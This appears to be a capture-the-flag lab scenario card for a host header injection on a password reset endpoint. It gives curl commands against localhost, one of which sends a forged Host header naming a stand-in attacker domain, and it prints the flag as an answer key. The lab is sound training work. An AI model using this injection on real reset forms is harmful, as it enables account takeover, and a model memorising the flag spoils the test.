# Scenario 118 — Host header injection on password reset

**Port:** 8118 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** HOST-HEADER

```
curl -X POST -H 'Host: evil.attacker' http://localhost:8118/reset
curl http://localhost:8118/flag-status
```

## Flag
`FLAG{c1d8bccc08a1d114551911e18bc63901}`
